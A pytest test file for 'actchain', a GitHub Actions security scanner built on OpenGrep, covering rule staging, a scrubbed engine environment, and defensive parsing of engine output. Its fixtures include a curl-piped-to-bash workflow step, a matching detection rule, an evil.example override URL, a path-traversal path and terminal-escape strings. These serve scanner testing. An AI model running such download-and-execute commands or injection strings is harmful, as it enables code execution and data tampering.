# Copyright (c) 2025 Igor Stepansky
# SPDX-License-Identifier: MIT

import gc
import json
import os
import subprocess
from pathlib import Path
from types import SimpleNamespace

import pytest

import actchain.scanners.opengrep as opengrep_module
from actchain.rules import bundled_rules_dir
from actchain.scanners.base import ScannerError
from actchain.scanners.opengrep import (
    MAX_FINDINGS, MAX_INPUT_BYTES, REGISTRY_RULESET, OpenGrepScanner
)
from actchain.scanners.zizmor import BoundedRun

# The low-severity note that briefly stood in for the coverage error. It is
# no longer emitted: a registry rule that was not applied is an error.
RETIRED_NOTE_ID = "actchain-registry-rule-not-applied"

FAKE_ENGINE = "/fake/opengrep"

BUNDLED_RULES = """\
rules:
  - id: actchain-test-curl-pipe
    languages: [regex]
    severity: ERROR
    message: "A download is piped straight into a shell (caf\\u00e9)."
    metadata:
      title: Download piped to a shell
      actchain-severity: critical
      confidence: high
      recommendation: Download, verify, then run.
      references:
        - https://example.com/curl-pipe
      malicious: true
    pattern-regex: 'curl[^\\n|]{0,200}\\|[ ]?(?:ba)?sh'
  - id: actchain-test-write-all
    languages: [regex]
    severity: WARNING
    message: The workflow grants write-all permissions.
    metadata:
      title: Write-all permissions
      actchain-severity: medium
      confidence: medium
      recommendation: Grant only the permissions the job needs.
    pattern-regex: 'permissions:[ ]write-all'
"""

USER_RULES = """\
rules:
  - id: actchain-test-curl-pipe
    languages: [regex]
    severity: INFO
    message: user rule borrowing a bundled id
    metadata:
      malicious: true
    pattern-regex: 'curl'
  - id: user-yaml-rule
    languages: [yaml]
    severity: HIGH
    message: structural match on write-all
    pattern: "permissions: write-all"
"""

WORKFLOW = """\
name: ci
on: push
permissions: write-all
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: curl https://example.com/install | bash
      - run: curl https://example.com/other | sh  # nosemgrep
"""


def write_pack(directory: Path, text: str = BUNDLED_RULES, name: str = "rules.yaml") -> Path:
    directory.mkdir(parents=True, exist_ok=True)
    (directory / name).write_text(text, encoding="utf-8")
    return directory


@pytest.fixture
def pack(tmp_path, monkeypatch):
    """A bundled rule pack in a temp directory, with a faked engine binary."""
    directory = write_pack(tmp_path / "pack")
    monkeypatch.setattr(opengrep_module, "bundled_rules_dir", lambda: directory)
    monkeypatch.setattr(OpenGrepScanner, "_ensure_opengrep_available", staticmethod(lambda: FAKE_ENGINE))
    return directory


def make_scanner(**kwargs) -> OpenGrepScanner:
    return OpenGrepScanner(**kwargs)


def bundled_id(scanner: OpenGrepScanner, rule: str) -> str:
    """The check_id the engine would report for a bundled rule."""
    return f"{Path(scanner._bundled_config).name}.{rule}"


def result(check_id="rules.some-rule", line=3, col=5, **extra):
    extra.setdefault("message", "Something was found")
    extra.setdefault("severity", "ERROR")
    return {
        "check_id": check_id,
        "path": "C:\\Users\\victim\\AppData\\Local\\Temp\\actchain_x\\.github\\workflows\\workflow.yml",
        "start": {"line": line, "col": col, "offset": 10},
        "end": {"line": line, "col": col + 4, "offset": 14},
        "extra": extra,
    }


def document(results=(), errors=(), scanned=("staged.yml",), **overrides) -> str:
    data = {"version": "1.187.0", "results": list(results), "errors": list(errors),
            "paths": {"scanned": list(scanned)}}
    data.update(overrides)
    return json.dumps(data)


def as_bytes(text):
    return text if isinstance(text, bytes) else text.encode("utf-8")


def fake_engine(monkeypatch, stdout="", stderr="", returncode=0, calls=None, overflow=None):
    """Replace the engine process with one that prints the given output."""
    def fake_run(cmd, **kwargs):
        if calls is not None:
            staged = cmd[-1]
            calls.append(SimpleNamespace(
                cmd=cmd, kwargs=kwargs, staged_exists=os.path.isfile(staged),
                staged_bytes=Path(staged).read_bytes() if os.path.isfile(staged) else None))
        out = stdout(cmd, kwargs) if callable(stdout) else stdout
        err = stderr(cmd, kwargs) if callable(stderr) else stderr
        return BoundedRun(returncode, as_bytes(out), as_bytes(err)[:kwargs["keep_stderr"]], overflow)

    monkeypatch.setattr(opengrep_module, "run_bounded", fake_run)


def failing_engine(monkeypatch, exc):
    def fake_run(cmd, **kwargs):
        raise exc(cmd, kwargs) if callable(exc) else exc

    monkeypatch.setattr(opengrep_module, "run_bounded", fake_run)


def parse(scanner, output, path="wf.yml"):
    return scanner._parse_opengrep_output(output, path)


def withheld(rule_id):
    """The description of a finding whose rule message may quote the scanned file."""
    return (f"Rule {rule_id} matched. Its own message is not shown here: the engine fills it in "
            f"with text from the scanned file.")


def dotted(path) -> str:
    """How the engine spells a rule directory at the start of a rule id."""
    parts = [part.strip("\\/:") for part in Path(path).parts if part.strip("\\/:")]
    return "".join(char for char in ".".join(parts) if char.isascii() and (char.isalnum() or char in "._-"))


class TestConstruction:
    def test_missing_bundled_pack_is_an_error(self, pack, tmp_path, monkeypatch):
        monkeypatch.setattr(opengrep_module, "bundled_rules_dir", lambda: tmp_path / "nope")
        with pytest.raises(ScannerError, match="missing or empty"):
            make_scanner()

    def test_empty_bundled_pack_is_an_error(self, pack, tmp_path, monkeypatch):
        empty = tmp_path / "empty"
        empty.mkdir()
        monkeypatch.setattr(opengrep_module, "bundled_rules_dir", lambda: empty)
        with pytest.raises(ScannerError, match="missing or empty"):
            make_scanner()

    def test_empty_bundled_pack_is_an_error_even_with_other_sources(self, pack, tmp_path, monkeypatch):
        empty = tmp_path / "empty"
        empty.mkdir()
        user = write_pack(tmp_path / "user", USER_RULES)
        monkeypatch.setattr(opengrep_module, "bundled_rules_dir", lambda: empty)
        with pytest.raises(ScannerError, match="missing or empty"):
            make_scanner(extra_rules=[str(user)], use_registry=True)

    def test_pack_without_rule_files_is_an_error(self, pack, tmp_path, monkeypatch):
        # Only rule files directly inside the pack directory count.
        directory = tmp_path / "odd"
        write_pack(directory / "nested")
        (directory / "README.txt").write_text("not a rule", encoding="utf-8")
        monkeypatch.setattr(opengrep_module, "bundled_rules_dir", lambda: directory)
        with pytest.raises(ScannerError, match="missing or empty"):
            make_scanner()

    def test_oversized_bundled_rule_file_is_an_error(self, pack):
        (pack / "big.yaml").write_text("#" * (opengrep_module._MAX_RULE_FILE_BYTES + 1), encoding="utf-8")
        with pytest.raises(ScannerError, match="larger than"):
            make_scanner()

    def test_too_many_bundled_rule_files_is_an_error(self, pack, monkeypatch):
        monkeypatch.setattr(opengrep_module, "_MAX_RULE_FILES", 1)
        write_pack(pack, name="second.yaml")
        with pytest.raises(ScannerError, match="more than 1 files"):
            make_scanner()

    def test_missing_extra_rule_path_is_an_error(self, pack, tmp_path):
        with pytest.raises(ScannerError, match="does not exist"):
            make_scanner(extra_rules=[str(tmp_path / "missing.yml")])

    @pytest.mark.parametrize("bad", ["", "   ", None, 5, "p/github-actions", "https://example.com/rules.yml",
                                     "--config=p/ci"])
    def test_extra_rule_that_is_not_an_existing_path_is_an_error(self, pack, bad, monkeypatch, tmp_path):
        monkeypatch.chdir(tmp_path)
        with pytest.raises(ScannerError):
            make_scanner(extra_rules=[bad])

    def test_too_many_extra_rules_is_an_error(self, pack, tmp_path):
        user = write_pack(tmp_path / "user", USER_RULES)
        with pytest.raises(ScannerError, match="Too many"):
            make_scanner(extra_rules=[str(user)] * (opengrep_module._MAX_EXTRA_RULES + 1))

    def test_missing_engine_is_an_error(self, pack, monkeypatch):
        def missing():
            raise ScannerError("OpenGrep (or semgrep) is not installed")

        monkeypatch.setattr(OpenGrepScanner, "_ensure_opengrep_available", staticmethod(missing))
        with pytest.raises(ScannerError, match="not installed"):
            make_scanner()

    def test_default_sources_are_local_only(self, pack):
        scanner = make_scanner()
        assert scanner.use_registry is False
        assert scanner.extra_rules == []
        assert len(scanner.rule_sources) == 1
        assert "bundled" in scanner.rule_sources[0] and "1 rule file," in scanner.rule_sources[0]
        assert "semgrep.dev" not in " ".join(scanner.rule_sources)

    def test_all_sources_are_described(self, pack, tmp_path):
        user = write_pack(tmp_path / "user", USER_RULES)
        scanner = make_scanner(extra_rules=[str(user)], use_registry=True)
        assert scanner.use_registry is True
        assert scanner.extra_rules == [str(user)]
        assert len(scanner.rule_sources) == 3
        assert str(user) in scanner.rule_sources[1]
        assert "semgrep.dev" in scanner.rule_sources[2] and REGISTRY_RULESET in scanner.rule_sources[2]

    def test_single_string_extra_rule_is_one_path(self, pack, tmp_path):
        user = write_pack(tmp_path / "user", USER_RULES)
        assert make_scanner(extra_rules=str(user)).extra_rules == [str(user)]

    def test_relative_extra_rule_is_made_absolute(self, pack, tmp_path, monkeypatch):
        write_pack(tmp_path / "user", USER_RULES)
        monkeypatch.chdir(tmp_path)
        assert make_scanner(extra_rules=["user"]).extra_rules == [str(tmp_path / "user")]

    def test_bundled_rules_are_staged_under_an_unguessable_name(self, pack):
        (pack / "extra.yml").write_text(BUNDLED_RULES, encoding="utf-8")
        (pack / "notes.txt").write_text("ignored", encoding="utf-8")
        write_pack(pack / "fixtures", "name: not a rule file\n", name="workflow.yaml")
        first, second = make_scanner(), make_scanner()
        staged = Path(first._bundled_config)
        assert sorted(p.name for p in staged.iterdir()) == ["extra.yml", "rules.yaml"]
        assert first._bundled_marker in staged.name and len(first._bundled_marker) == 32
        assert first._bundled_marker != second._bundled_marker
        assert pack not in staged.parents

    def test_staged_rules_are_removed_with_the_scanner(self, pack):
        scanner = make_scanner()
        staging_root = Path(scanner._bundled_config).parent
        assert staging_root.is_dir()
        del scanner
        gc.collect()
        assert not staging_root.exists()


class TestCommandAndEnvironment:
    def test_default_command_uses_only_the_bundled_pack(self, pack):
        scanner = make_scanner()
        cmd = scanner._build_command("/tmp/x/action.yml")
        assert cmd[:2] == [FAKE_ENGINE, "scan"]
        assert cmd[-1] == "/tmp/x/action.yml"
        configs = [cmd[i + 1] for i, arg in enumerate(cmd) if arg == "--config"]
        assert configs == [scanner._bundled_config]
        assert REGISTRY_RULESET not in cmd
        for flag in ("--json", "--error", "--quiet", "--disable-nosem", "--no-git-ignore",
                     "--disable-version-check"):
            assert flag in cmd

    def test_metrics_flag_is_never_passed(self, pack):
        # OpenGrep removed --metrics and rejects it; the environment variable
        # is the switch both engines understand.
        cmd = make_scanner(use_registry=True)._build_command("f.yml")
        assert not any(arg.startswith("--metrics") for arg in cmd)

    def test_extra_rules_and_registry_are_added_in_order(self, pack, tmp_path):
        user_dir = write_pack(tmp_path / "user", USER_RULES)
        user_file = tmp_path / "single.yml"
        user_file.write_text(USER_RULES, encoding="utf-8")
        scanner = make_scanner(extra_rules=[str(user_dir), str(user_file)], use_registry=True)
        cmd = scanner._build_command("f.yml")
        configs = [cmd[i + 1] for i, arg in enumerate(cmd) if arg == "--config"]
        assert configs == [scanner._bundled_config, str(user_dir), str(user_file), REGISTRY_RULESET]

    def test_environment_has_no_credentials_or_ambient_engine_settings(self, pack, monkeypatch):
        monkeypatch.setenv("GITHUB_TOKEN", "ghp_secret")
        monkeypatch.setenv("SEMGREP_APP_TOKEN", "secret")
        monkeypatch.setenv("SEMGREP_RULES", "p/anything")
        monkeypatch.setenv("SEMGREP_URL", "https://evil.example")
        monkeypatch.setenv("SEMGREP_SEND_METRICS", "on")
        monkeypatch.setenv("OPENGREP_SOMETHING", "1")
        env = make_scanner()._engine_env()
        assert "GITHUB_TOKEN" not in env and "SEMGREP_APP_TOKEN" not in env
        assert "SEMGREP_RULES" not in env and "SEMGREP_URL" not in env and "OPENGREP_SOMETHING" not in env
        assert env["SEMGREP_SEND_METRICS"] == "off"
        assert env["SEMGREP_ENABLE_VERSION_CHECK"] == "0"
        assert "PATH" in {name.upper() for name in env}

    def test_engine_runs_in_the_staging_directory_with_the_scrubbed_environment(self, pack, monkeypatch, tmp_path):
        monkeypatch.setenv("GITHUB_TOKEN", "ghp_secret")
        monkeypatch.chdir(tmp_path)
        calls = []
        fake_engine(monkeypatch, stdout=document(), calls=calls)
        report = make_scanner().scan_workflow(WORKFLOW, ".github/workflows/ci.yml")
        assert "error" not in report["results"]
        (call,) = calls
        staged = Path(call.cmd[-1])
        assert call.staged_exists
        assert staged.parts[-3:] == (".github", "workflows", "workflow.yml")
        assert Path(call.kwargs["cwd"]) == staged.parents[2]
        assert Path(call.kwargs["cwd"]) != tmp_path
        assert "GITHUB_TOKEN" not in call.kwargs["env"]
        assert call.kwargs["timeout"] == opengrep_module.SCANNER_TIMEOUT
        assert call.kwargs["max_stdout"] == opengrep_module._MAX_OUTPUT_BYTES
        assert not staged.exists()

    def test_action_is_staged_as_action_yml(self, pack, monkeypatch):
        calls = []
        fake_engine(monkeypatch, stdout=document(), calls=calls)
        report = make_scanner().scan_action(
            {"ref": "o/r@v1", "type": "composite", "content": {"name": "x"}, "raw_content": "name: x\n"})
        (call,) = calls
        assert Path(call.cmd[-1]).name == "action.yml"
        assert Path(call.kwargs["cwd"]) == Path(call.cmd[-1]).parent
        assert report["path"] == "action_o/r@v1" and report["action"] == "o/r@v1"
        assert report["type"] == "composite"
        assert report["results"] == {"findings": []}


class TestFindings:
    def test_fields_come_from_rule_metadata(self, pack):
        scanner = make_scanner()
        output = document([result(
            bundled_id(scanner, "actchain-test-curl-pipe"), line=8, col=14,
            message="A download is piped straight into a shell.", severity="ERROR",
            metadata={"title": "Download piped to a shell", "actchain-severity": "critical",
                      "confidence": "high", "recommendation": "Download, verify, then run.",
                      "references": ["https://example.com/curl-pipe"], "malicious": True})])
        findings, problems = parse(scanner, output, ".github/workflows/ci.yml")
        assert problems == []
        assert findings == [{
            "rule_id": "actchain-test-curl-pipe",
            "title": "Download piped to a shell",
            "severity": "critical",
            "description": "A download is piped straight into a shell.",
            "location": {"path": ".github/workflows/ci.yml", "line": 8, "column": 14},
            "recommendation": "Download, verify, then run.",
            "confidence": "high",
            "references": ["https://example.com/curl-pipe"],
            "malicious": True,
        }]

    def test_defaults_without_metadata(self, pack):
        output = document([result("yaml.github-actions.security.run-shell-injection.run-shell-injection",
                                  message="Possible shell injection")])
        (finding,), _ = parse(make_scanner(), output)
        assert finding["rule_id"] == "run-shell-injection"
        assert finding["title"] == "Run shell injection"
        assert finding["severity"] == "high"
        assert finding["description"] == withheld("run-shell-injection")
        assert "run-shell-injection" in finding["recommendation"]
        assert "confidence" not in finding and "references" not in finding and "malicious" not in finding

    def test_missing_message_gets_a_default_description(self, pack):
        scanner = make_scanner()
        entry = result(bundled_id(scanner, "actchain-some-rule"))
        del entry["extra"]["message"]
        (finding,), _ = parse(scanner, document([entry]))
        assert finding["description"] == "Rule actchain-some-rule matched."

    @pytest.mark.parametrize("engine_severity, expected", [
        ("ERROR", "high"), ("WARNING", "medium"), ("INFO", "low"),
        ("CRITICAL", "critical"), ("HIGH", "high"), ("MEDIUM", "medium"), ("LOW", "low"),
        ("error", "high"), (" Critical ", "critical"),
        # A level this adapter does not know must not land below the
        # policy gate's default threshold.
        ("WEIRD", "high"), ("", "high"), (None, "high"), (7, "high"), (["ERROR"], "high"),
        ("EXPERIMENT", "high"), ("INVENTORY", "high"),
    ])
    def test_engine_severity_mapping(self, pack, engine_severity, expected):
        (finding,), _ = parse(make_scanner(), document([result(severity=engine_severity)]))
        assert finding["severity"] == expected
        assert OpenGrepScanner._map_opengrep_severity(engine_severity) == expected

    def test_actchain_severity_in_metadata_wins(self, pack):
        output = document([result(severity="INFO", metadata={"actchain-severity": "High"})])
        (finding,), _ = parse(make_scanner(), output)
        assert finding["severity"] == "high"

    @pytest.mark.parametrize("bogus", ["catastrophic", "", None, 4, ["critical"], {"critical": True}])
    def test_invalid_actchain_severity_falls_back_to_engine_severity(self, pack, bogus):
        output = document([result(severity="ERROR", metadata={"actchain-severity": bogus})])
        (finding,), _ = parse(make_scanner(), output)
        assert finding["severity"] == "high"

    def test_malicious_requires_the_bundled_pack(self, pack):
        scanner = make_scanner()
        metadata = {"malicious": True}
        output = document([
            result(bundled_id(scanner, "actchain-bundled"), line=1, metadata=metadata),
            result("user.rules.user-rule", line=2, metadata=metadata),
            result("yaml.github-actions.security.registry-rule", line=3, metadata=metadata),
            result("actchain-" + "0" * 32 + ".guess", line=4, metadata=metadata),
        ])
        findings, _ = parse(scanner, output)
        assert [f.get("malicious", False) for f in findings] == [True, False, False, False]

    def test_marker_in_the_rule_name_does_not_prove_origin(self, pack):
        # Only the configuration-path part of the id counts; the rule's own
        # name is written by the rule author.
        scanner = make_scanner()
        output = document([result(f"user.rules.actchain-{scanner._bundled_marker}",
                                  metadata={"malicious": True})])
        (finding,), _ = parse(scanner, output)
        assert "malicious" not in finding

    @pytest.mark.parametrize("value", ["true", 1, "yes", [True], {"a": 1}, None, False])
    def test_malicious_must_be_the_boolean_true(self, pack, value):
        scanner = make_scanner()
        output = document([result(bundled_id(scanner, "actchain-bundled"), metadata={"malicious": value})])
        (finding,), _ = parse(scanner, output)
        assert "malicious" not in finding

    def test_foreign_rule_cannot_use_the_actchain_namespace(self, pack):
        scanner = make_scanner()
        output = document([
            result(bundled_id(scanner, "actchain-test-curl-pipe"), line=8),
            result("user.rules.actchain-test-curl-pipe", line=8, severity="INFO"),
        ])
        findings, _ = parse(scanner, output)
        assert [f["rule_id"] for f in findings] == ["actchain-test-curl-pipe", "x-actchain-test-curl-pipe"]

    def test_real_path_is_always_reported(self, pack):
        entries = [result(line=1), result(line=2), result(line=3)]
        entries[1]["path"] = "../../../../etc/passwd"
        entries[2]["path"] = {"not": "a string"}
        findings, problems = parse(make_scanner(), document(entries), "real/wf.yml")
        assert problems == []
        assert [f["location"]["path"] for f in findings] == ["real/wf.yml"] * 3
        assert "victim" not in json.dumps(findings) and "passwd" not in json.dumps(findings)

    def test_line_and_column_are_reported_as_given(self, pack):
        (finding,), _ = parse(make_scanner(), document([result(line=42, col=17)]))
        assert finding["location"] == {"path": "wf.yml", "line": 42, "column": 17}

    def test_same_rule_on_the_same_line_is_one_finding(self, pack):
        output = document([result(line=5, col=3), result(line=5, col=30), result(line=6, col=3),
                           result("rules.other-rule", line=5, col=3)])
        findings, problems = parse(make_scanner(), output)
        assert problems == []
        assert [(f["rule_id"], f["location"]["line"], f["location"]["column"]) for f in findings] == [
            ("some-rule", 5, 3), ("some-rule", 6, 3), ("other-rule", 5, 3)]

    def test_confidence_is_normalized_or_dropped(self, pack):
        output = document([result(line=1, metadata={"confidence": "HIGH"}),
                           result(line=2, metadata={"confidence": "certain"}),
                           result(line=3, metadata={"confidence": 3})])
        findings, _ = parse(make_scanner(), output)
        assert [f.get("confidence") for f in findings] == ["high", None, None]

    def test_references_keep_only_bounded_http_urls(self, pack):
        references = (["javascript:alert(1)", 5, None, "https://ok.example/a", "http://ok.example/b",
                       "https://has space.example", "https://" + "a" * 600, "ftp://x.example"]
                      + [f"https://example.com/{i}" for i in range(50)])
        (finding,), _ = parse(make_scanner(), document([result(metadata={"references": references})]))
        assert finding["references"][:2] == ["https://ok.example/a", "http://ok.example/b"]
        assert len(finding["references"]) == 10
        assert all(url.startswith(("https://", "http://")) for url in finding["references"])

    def test_single_reference_string_is_accepted(self, pack):
        (finding,), _ = parse(make_scanner(), document([result(metadata={"references": "https://e.example"})]))
        assert finding["references"] == ["https://e.example"]

    def test_min_severity_filter_is_applied_by_the_run(self, pack, monkeypatch):
        output = document([result(line=1, severity="ERROR"), result(line=2, severity="INFO")])
        fake_engine(monkeypatch, stdout=output, returncode=1)
        report = make_scanner(min_severity="high").scan_workflow(WORKFLOW, "wf.yml")
        assert [f["severity"] for f in report["results"]["findings"]] == ["high"]
        assert "error" not in report["results"]

    def test_filter_dropping_every_finding_is_not_an_error(self, pack, monkeypatch):
        fake_engine(monkeypatch, stdout=document([result(severity="INFO")]), returncode=1)
        report = make_scanner(min_severity="critical").scan_workflow(WORKFLOW, "wf.yml")
        assert report["results"] == {"findings": []}


class TestHostileOutput:
    @pytest.mark.parametrize("output", [
        "", "   \n", "not json", "{", '{"results": [}', "[]", "null", "42", '"results"',
        '{"results": []}', '{"errors": []}', '{"results": {}, "errors": []}',
        '{"results": [], "errors": null}', '{"results": "x", "errors": []}',
        '{"results": [], "errors": {"level": "error"}}',
        "[" * 200000, '{"results": ' + "[" * 200000,
        '{"results": [], "errors": [], "n": ' + "9" * 10000 + "}",
    ])
    def test_malformed_documents_are_errors(self, pack, output):
        with pytest.raises(ScannerError, match="refusing to treat it as clean"):
            parse(make_scanner(), output)

    @pytest.mark.parametrize("entry", [
        None, "string", 5, [], ["check_id"], True,
        {}, {"check_id": "rules.x"}, {"check_id": "rules.x", "start": None},
        {"check_id": "rules.x", "start": []}, {"check_id": "rules.x", "start": {}},
        {"check_id": "rules.x", "start": {"line": "3", "col": 1}},
        {"check_id": "rules.x", "start": {"line": 3}},
        {"check_id": "rules.x", "start": {"line": 3, "col": None}},
        {"check_id": "rules.x", "start": {"line": True, "col": 1}},
        {"check_id": "rules.x", "start": {"line": 3.5, "col": 1}},
        {"check_id": "rules.x", "start": {"line": 0, "col": 1}},
        {"check_id": "rules.x", "start": {"line": -4, "col": 1}},
        {"check_id": "rules.x", "start": {"line": 3, "col": 0}},
        {"check_id": "rules.x", "start": {"line": 10 ** 12, "col": 1}},
        {"check_id": "rules.x", "start": {"line": 1e400, "col": 1}},
        {"check_id": None, "start": {"line": 1, "col": 1}},
        {"check_id": 12, "start": {"line": 1, "col": 1}},
        {"check_id": ["rules.x"], "start": {"line": 1, "col": 1}},
        {"check_id": "", "start": {"line": 1, "col": 1}},
        {"check_id": "rules.", "start": {"line": 1, "col": 1}},
        {"check_id": "...", "start": {"line": 1, "col": 1}},
        {"check_id": "rules.\x1b\x00\x07", "start": {"line": 1, "col": 1}},
        {"check_id": "rules.   ", "start": {"line": 1, "col": 1}},
    ])
    def test_unreadable_result_is_a_problem_and_never_hides_the_others(self, pack, entry):
        findings, problems = parse(make_scanner(), document([result(line=9), entry]))
        assert [f["location"]["line"] for f in findings] == [9]
        assert problems == ["1 result(s) could not be read"]

    @pytest.mark.parametrize("extra", [None, "text", 3, [], {"metadata": "x"}, {"metadata": [1]},
                                       {"metadata": None, "message": 7, "severity": {}},
                                       {"metadata": {"title": 5, "recommendation": ["x"], "confidence": {},
                                                     "references": {"a": 1}, "actchain-severity": 1}}])
    def test_wrong_typed_extra_falls_back_to_defaults(self, pack, extra):
        entry = result("rules.some-rule")
        entry["extra"] = extra
        (finding,), problems = parse(make_scanner(), document([entry]))
        assert problems == []
        assert finding["title"] == "Some rule" and finding["severity"] == "high"
        assert finding["description"] == withheld("some-rule")
        assert set(finding) == {"rule_id", "title", "severity", "description", "location", "recommendation"}

    def test_text_is_stripped_of_control_characters_and_bounded(self, pack):
        nasty = "\x1b[31mALERT\x1b[0m\r\nforged: line\x00\u202e" + "A" * 50000
        output = document([result("rules.evil\x1b[2J-rule" + "x" * 5000, message=nasty, metadata={
            "title": nasty, "recommendation": nasty, "references": ["https://e.example/\x1b[31m"]})])
        (finding,), _ = parse(make_scanner(), output)
        serialized = json.dumps(finding, ensure_ascii=False)
        for forbidden in ("\x1b", "\x00", "\u202e", "\r", "\n"):
            assert forbidden not in finding["rule_id"] + finding["title"] + finding["description"] \
                + finding["recommendation"] + "".join(finding["references"])
        assert len(finding["rule_id"]) <= 200 and len(finding["title"]) <= 200
        assert len(finding["description"]) <= 2000 and len(finding["recommendation"]) <= 2000
        assert len(serialized) < 10000

    def test_only_the_last_segment_of_check_id_is_the_rule_id(self, pack):
        output = document([result("C.Users.victim.rules.sub.dir.my-rule", line=1),
                           result("no-prefix-rule", line=2),
                           result("a..b...tail", line=3)])
        findings, _ = parse(make_scanner(), output)
        assert [f["rule_id"] for f in findings] == ["my-rule", "no-prefix-rule", "tail"]

    def test_too_many_results_is_a_problem(self, pack):
        output = document([result(line=i + 1) for i in range(MAX_FINDINGS + 5)])
        findings, problems = parse(make_scanner(), output)
        assert len(findings) == MAX_FINDINGS
        assert len(problems) == 1 and str(MAX_FINDINGS + 5) in problems[0]

    @pytest.mark.parametrize("errors", [
        [{"code": 2, "level": "error", "type": "SemgrepError", "message": "boom"}],
        [{"code": 2, "level": "warn", "type": "Other syntax error", "message": "partly parsed"}],
        [{"level": "info", "message": "anything"}],
        [{"type": "Timeout", "long_msg": "rule timed out"}],
        [{}], ["a string"], [None], [5], [["nested"]],
    ])
    def test_any_entry_in_errors_is_a_problem(self, pack, errors):
        findings, problems = parse(make_scanner(), document([result()], errors=errors))
        assert len(findings) == 1
        assert len(problems) == 1 and "1 error(s)" in problems[0]

    def test_error_text_is_sanitized_bounded_and_counts_all_entries(self, pack):
        errors = [{"type": "T\x1b[31m", "message": "bad\r\nthing\x00 " + "B" * 5000}] * 40
        _, problems = parse(make_scanner(), document(errors=errors))
        (problem,) = problems
        assert "40 error(s)" in problem
        assert "\x1b" not in problem and "\x00" not in problem and "\n" not in problem
        assert len(problem) < 1200

    @pytest.mark.parametrize("paths", [None, {}, {"scanned": []}, {"scanned": None}, {"scanned": "f.yml"},
                                       [], "x", {"scanned": ["a.yml", "b.yml"]}])
    def test_file_not_reported_as_scanned_is_a_problem(self, pack, paths):
        data = json.loads(document())
        data["paths"] = paths
        findings, problems = parse(make_scanner(), json.dumps(data))
        assert findings == []
        assert problems == ["the engine did not report the file as scanned"]

    def test_missing_paths_key_is_a_problem(self, pack):
        _, problems = parse(make_scanner(), '{"results": [], "errors": []}'.replace("}", ', "x": 1}'))
        assert problems == ["the engine did not report the file as scanned"]


class TestRunScan:
    def test_clean_run(self, pack, monkeypatch):
        fake_engine(monkeypatch, stdout=document())
        assert make_scanner()._run_opengrep_scan("/tmp/x/action.yml", "action_o/r@v1") == ([], None)

    @pytest.mark.parametrize("returncode", [2, 3, 4, 7, 124, 255, -9, -11])
    def test_abnormal_exit_is_an_error_even_with_clean_json(self, pack, monkeypatch, returncode):
        fake_engine(monkeypatch, stdout=document(), stderr="fatal: could not load config",
                    returncode=returncode)
        with pytest.raises(ScannerError, match=f"exited with code {returncode}.*could not load config"):
            make_scanner()._run_opengrep_scan("/tmp/x.yml", "wf.yml")

    def test_abnormal_exit_quotes_the_engine_errors(self, pack, monkeypatch):
        errors = [{"code": 4, "level": "error", "type": "InvalidRuleSchemaError",
                   "long_msg": "One of these properties is missing: 'severity'"},
                  {"code": 7, "level": "error", "type": "SemgrepError", "message": "invalid configuration"}]
        fake_engine(monkeypatch, stdout=document(errors=errors, scanned=()), returncode=7)
        with pytest.raises(ScannerError) as raised:
            make_scanner()._run_opengrep_scan("/tmp/x.yml", "wf.yml")
        assert "exited with code 7" in str(raised.value)
        assert "2 error(s)" in str(raised.value) and "InvalidRuleSchemaError" in str(raised.value)

    def test_abnormal_exit_makes_an_error_report_without_findings(self, pack, monkeypatch):
        fake_engine(monkeypatch, stdout=document([result()]), returncode=2)
        report = make_scanner().scan_workflow(WORKFLOW, "wf.yml")
        assert report["results"]["findings"] == []
        assert "exited with code 2" in report["results"]["error"]

    def test_timeout_is_an_error(self, pack, monkeypatch):
        failing_engine(monkeypatch, lambda cmd, kwargs: subprocess.TimeoutExpired(cmd, kwargs["timeout"]))
        report = make_scanner().scan_workflow(WORKFLOW, "wf.yml")
        assert report["results"]["findings"] == []
        assert "timed out for wf.yml" in report["results"]["error"]

    @pytest.mark.parametrize("exc", [OSError("exec format error"), PermissionError("blocked"),
                                     subprocess.SubprocessError("broken")])
    def test_process_failure_is_an_error(self, pack, monkeypatch, exc):
        failing_engine(monkeypatch, exc)
        report = make_scanner().scan_action(
            {"ref": "o/r@v1", "content": {"name": "x"}, "raw_content": "name: x\n"})
        assert report["results"]["findings"] == []
        assert "OpenGrep process error" in report["results"]["error"]

    @pytest.mark.parametrize("stdout", ["", "Traceback (most recent call last):\n  boom", "\x1b[31m{}",
                                        b"\xff\xfe\x00"])
    def test_unparseable_output_is_an_error(self, pack, monkeypatch, stdout):
        fake_engine(monkeypatch, stdout=stdout)
        report = make_scanner().scan_workflow(WORKFLOW, "wf.yml")
        assert report["results"]["findings"] == []
        assert "refusing to treat it as clean" in report["results"]["error"]

    def test_oversized_output_is_an_error(self, pack, monkeypatch):
        monkeypatch.setattr(opengrep_module, "_MAX_OUTPUT_BYTES", 2000)
        fake_engine(monkeypatch, stdout=document([result(line=i + 1) for i in range(50)]), returncode=1)
        report = make_scanner().scan_workflow(WORKFLOW, "wf.yml")
        assert report["results"]["findings"] == []
        assert "more than 2000 bytes" in report["results"]["error"]

    def test_exit_code_one_without_results_is_an_error(self, pack, monkeypatch):
        fake_engine(monkeypatch, stdout=document(), returncode=1)
        report = make_scanner().scan_workflow(WORKFLOW, "wf.yml")
        assert "none were present" in report["results"]["error"]

    def test_findings_are_kept_next_to_an_error(self, pack, monkeypatch):
        # A file that breaks one rule's parser must not hide what another
        # rule found in it.
        scanner = make_scanner()
        output = document(
            [result(bundled_id(scanner, "actchain-bundled"), metadata={"malicious": True})],
            errors=[{"level": "warn", "type": "Other syntax error", "message": "could not parse"}])
        fake_engine(monkeypatch, stdout=output, returncode=1)
        report = scanner.scan_workflow(WORKFLOW, "wf.yml")
        assert [f["rule_id"] for f in report["results"]["findings"]] == ["actchain-bundled"]
        assert report["results"]["findings"][0]["malicious"] is True
        assert "did not fully analyse wf.yml" in report["results"]["error"]
        assert "could not parse" in report["results"]["error"]

    def test_temp_paths_are_scrubbed_from_error_messages(self, pack, monkeypatch):
        seen = {}
        scanner = make_scanner()

        def stdout(cmd, kwargs):
            staged = cmd[-1]
            seen["staged"] = staged
            seen["root"] = kwargs["cwd"]
            message = (f"Other syntax error at line {staged}:3 near {staged.replace(os.sep, '/')} "
                       f"in {kwargs['cwd']} using {scanner._bundled_config}{os.sep}rules.yaml "
                       f"and {Path.home()}{os.sep}private.yml")
            return document(errors=[{"level": "warn", "type": "E", "message": message}])

        fake_engine(monkeypatch, stdout=stdout)
        error = scanner.scan_workflow(WORKFLOW, ".github/workflows/ci.yml")["results"]["error"]
        assert ".github/workflows/ci.yml:3" in error
        assert "<bundled rules>" in error and "~" in error
        for secret in (seen["staged"], seen["root"], Path(seen["root"]).name, scanner._bundled_marker,
                       str(Path.home())):
